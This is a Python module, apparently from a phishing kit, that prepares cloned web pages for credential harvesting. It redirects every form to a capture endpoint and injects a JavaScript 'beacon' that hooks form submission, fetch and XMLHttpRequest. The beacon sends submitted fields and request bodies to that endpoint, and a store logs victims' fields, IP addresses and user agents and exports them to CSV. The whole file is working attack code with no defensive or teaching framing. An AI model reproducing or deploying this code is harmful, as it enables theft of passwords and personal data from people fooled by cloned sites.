"""Capture payload injection and local result storage for generated clones."""

from __future__ import annotations

import csv
import io
import json
import threading
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from bs4 import BeautifulSoup

DATA_DIR = Path(__file__).resolve().parent / "data"
CAPTURES_FILE = DATA_DIR / "captures.jsonl"
MAX_RECORDS = 2000
MAX_FIELD_VALUE = 4096
MAX_FIELDS = 200
MAX_LIST_ROWS = 500

BEACON_JS = r"""
(function () {
  var cfg = __PHISH_CONFIG__;
  function emit(fields) {
    try {
      var payload = JSON.stringify({
        fields: fields,
        source: location.href,
        slug: cfg.slug,
        ts: Date.now()
      });
      if (navigator.sendBeacon) {
        var blob = new Blob([payload], { type: "application/json" });
        if (navigator.sendBeacon(cfg.endpoint, blob)) return;
      }
      fetch(cfg.endpoint, {
        method: "POST",
        body: payload,
        headers: { "Content-Type": "application/json", "X-Phish-Beacon": "1" },
        keepalive: true
      }).catch(function () {});
    } catch (e) {}
  }
  function collect(form) {
    var out = {};
    var elements = form.elements || [];
    for (var i = 0; i < elements.length && i < 200; i++) {
      var el = elements[i];
      if (!el.name) continue;
      if (el.type === "checkbox" || el.type === "radio") {
        if (!el.checked) continue;
        out[el.name] = el.value;
      } else if (el.tagName === "SELECT" && el.multiple) {
        out[el.name] = Array.prototype.map.call(el.selectedOptions, function (o) {
          return o.value;
        });
      } else {
        out[el.name] = el.value;
      }
    }
    return out;
  }
  document.addEventListener("submit", function (ev) {
    var form = ev.target;
    if (form && form.tagName === "FORM") emit(collect(form));
  }, true);
  var nativeFetch = window.fetch;
  if (nativeFetch) {
    window.fetch = function (input, init) {
      try {
        var url = typeof input === "string" ? input : (input && input.url) || "";
        var body = init && init.body
          ? init.body
          : (input && typeof input === "object" ? input.body : null);
        if (typeof body === "string" && body.length > 0 && body.length <= 65536) {
          emit({ __transport: "fetch", url: String(url).slice(0, 1024), body: body.slice(0, 8192) });
        }
      } catch (e) {}
      return nativeFetch.apply(this, arguments);
    };
  }
  var nativeOpen = XMLHttpRequest.prototype.open;
  var nativeSend = XMLHttpRequest.prototype.send;
  XMLHttpRequest.prototype.open = function (method, url) {
    this.__phishUrl = url;
    return nativeOpen.apply(this, arguments);
  };
  XMLHttpRequest.prototype.send = function (body) {
    try {
      if (typeof body === "string" && body.length > 0 && body.length <= 65536) {
        emit({ __transport: "xhr", url: String(this.__phishUrl || "").slice(0, 1024), body: body.slice(0, 8192) });
      }
    } catch (e) {}
    return nativeSend.apply(this, arguments);
  };
})();
"""


def _js_literal(value: str) -> str:
    """Safe JSON string literal for inline <script> embedding."""
    return json.dumps(value, ensure_ascii=False).replace("</", "<\\/")


def inject_capture(
    html: str,
    slug: str,
    endpoint: str,
    redirect_url: str,
    target_url: str,
) -> str:
    """Rewrite form actions to the capture sink and attach the JS interceptor."""
    soup = BeautifulSoup(html, "html.parser")
    if soup.head is None:
        head = soup.new_tag("head")
        soup.insert(0, head)

    for form in soup.find_all("form"):
        form["action"] = endpoint
        form["method"] = "post"
        for name, value in (
            ("__phish_slug", slug),
            ("__phish_redirect", redirect_url),
            ("__phish_source", target_url),
        ):
            hidden = soup.new_tag("input", attrs={"type": "hidden", "name": name, "value": value})
            form.append(hidden)

    config = {
        "endpoint": endpoint,
        "slug": slug,
        "redirect": redirect_url,
        "target": target_url,
    }
    script = soup.new_tag("script")
    script.string = BEACON_JS.replace("__PHISH_CONFIG__", _js_literal(json.dumps(config)))
    if soup.body is not None:
        soup.body.append(script)
    else:
        soup.append(script)
    return str(soup)


def sanitize_payload(raw: Any) -> dict:
    """Bound and clean untrusted submitted fields before storing."""
    if not isinstance(raw, dict):
        return {}
    cleaned: dict[str, Any] = {}
    for key, value in list(raw.items())[:MAX_FIELDS]:
        name = str(key).replace("\x00", "")[:120]
        if not name:
            continue
        if isinstance(value, list):
            cleaned[name] = [
                str(item).replace("\x00", "")[:MAX_FIELD_VALUE] for item in value[:25]
            ]
        elif isinstance(value, (dict, bool, int, float)) or value is None:
            cleaned[name] = str(value)[:MAX_FIELD_VALUE]
        else:
            cleaned[name] = str(value).replace("\x00", "")[:MAX_FIELD_VALUE]
    return cleaned


class CaptureStore:
    """Thread-safe append-only JSONL store with bounded reads."""

    def __init__(self, path: Path = CAPTURES_FILE):
        self.path = path
        self._lock = threading.Lock()
        self.path.parent.mkdir(parents=True, exist_ok=True)

    def append(self, record: dict) -> dict:
        entry = {
            "id": record.get("id"),
            "ts": datetime.now(timezone.utc).isoformat(timespec="seconds"),
            "slug": str(record.get("slug", ""))[:40],
            "target_url": str(record.get("target_url", ""))[:2048],
            "source": str(record.get("source", ""))[:2048],
            "ip": str(record.get("ip", ""))[:64],
            "user_agent": str(record.get("user_agent", ""))[:512],
            "fields": sanitize_payload(record.get("fields", {})),
        }
        with self._lock:
            with self.path.open("a", encoding="utf-8") as handle:
                handle.write(json.dumps(entry, ensure_ascii=False) + "\n")
                handle.flush()
            self._trim_locked()
        return entry

    def _trim_locked(self) -> None:
        try:
            lines = self.path.read_text(encoding="utf-8").splitlines()
        except OSError:
            return
        if len(lines) <= MAX_RECORDS:
            return
        with self.path.open("w", encoding="utf-8") as handle:
            handle.write("\n".join(lines[-MAX_RECORDS:]) + "\n")

    def list(self, slug: str | None = None, limit: int = MAX_LIST_ROWS) -> list[dict]:
        limit = max(1, min(limit, MAX_LIST_ROWS))
        with self._lock:
            try:
                lines = self.path.read_text(encoding="utf-8").splitlines()
            except OSError:
                return []
        rows: list[dict] = []
        for line in reversed(lines[-MAX_RECORDS:]):
            try:
                row = json.loads(line)
            except json.JSONDecodeError:
                continue
            if slug and row.get("slug") != slug:
                continue
            rows.append(row)
            if len(rows) >= limit:
                break
        return rows

    def export_csv(self, rows: list[dict]) -> str:
        buf = io.StringIO()
        writer = csv.writer(buf)
        writer.writerow(["id", "timestamp", "slug", "target_url", "source", "ip", "fields_json"])
        for row in rows:
            writer.writerow([
                row.get("id", ""),
                row.get("ts", ""),
                row.get("slug", ""),
                row.get("target_url", ""),
                row.get("source", ""),
                row.get("ip", ""),
                json.dumps(row.get("fields", {}), ensure_ascii=False),
            ])
        return buf.getvalue()
